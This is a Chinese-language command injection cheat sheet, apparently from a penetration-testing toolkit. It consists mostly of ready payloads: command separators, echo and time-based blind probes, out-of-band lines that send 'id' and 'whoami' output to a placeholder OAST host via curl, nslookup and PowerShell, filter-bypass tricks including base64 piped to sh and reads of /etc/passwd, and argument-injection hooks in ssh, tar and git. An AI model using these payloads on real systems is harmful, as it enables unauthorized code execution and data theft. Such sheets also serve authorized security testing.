# 命令注入

## 分隔符

```text
;   |   ||   &   &&   %0a   %0d   `cmd`   $(cmd)
```

Windows：`&`、`&&`、`|`、`||`、`%0a`；PowerShell：`;`、`|`、`&`。

## 回显与盲打

```bash
# 回显
; id
| whoami
$(id)
`id`

# 盲打（时间）
; sleep 3
| ping -c 3 127.0.0.1
& timeout /t 3

# 带外
; curl http://OAST_DOMAIN/$(id|base64 -w0)
; nslookup $(whoami).OAST_DOMAIN
; powershell -c "iwr http://OAST_DOMAIN/?d=$env:USERNAME"
```

## 过滤绕过

| 过滤 | 绕过 |
| --- | --- |
| 空格 | `${IFS}`、`$IFS$9`、`%09`、`<`、`{cat,flag}` |
| 关键字 | `c\at`、`ca''t`、`/bin/c?t`、通配符 `cat /etc/pass*` |
| 引号 | `$'cat'`、`$(printf cat)`、base64：`echo Y2F0|base64 -d|sh` |
| 斜杠 | `${PATH:0:1}`、`$(printf '\57')` |
| 长度限制 | 分段写入、`curl` 拉取脚本、`wget -O-` |
| 黑名单函数 | 换等价命令：`cat`→`tac/head/tail/more/less/awk/sed` |
| WAF | 编码、分块、Content-Type 切换（见 `rift-waf`） |

## 参数注入

不直接拼命令、而是拼参数时：

```text
--output=/path                    写文件
-oProxyCommand=...                ssh 参数注入
curl -o /path http://...          下载落地
tar --checkpoint-action=exec=sh   归档钩子
git -c core.sshCommand=...        配置注入
```

判定：命令/参数被执行（文件出现、回连、时间差），而不是只回显参数。

## 常见入口

- 文件名/路径、图片处理（ImageMagick `convert`）、PDF 生成、压缩包解压
- 网络工具：`ping`/`nslookup`/`curl` 的目标参数
- 定时任务、备份脚本、CI 变量
- 模板/报表导出

## 判定

- `hit`：命令输出进入响应，或 OAST 回连，或时间差稳定成立
- 假点：应用把输入当纯文本；只回显了拼接后的命令
- 失败：换分隔符、换编码、换入口；记录过滤规则

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 分隔符全被转义 | 试参数注入、换协议（如 `gopher`） |
| 无回显 | 时间盲打 / OAST / 写 Web 目录 |
| 只允许固定命令 | 找该命令的参数注入面 |
| 有 WAF | 降速、编码、分块；转 `rift-waf` |
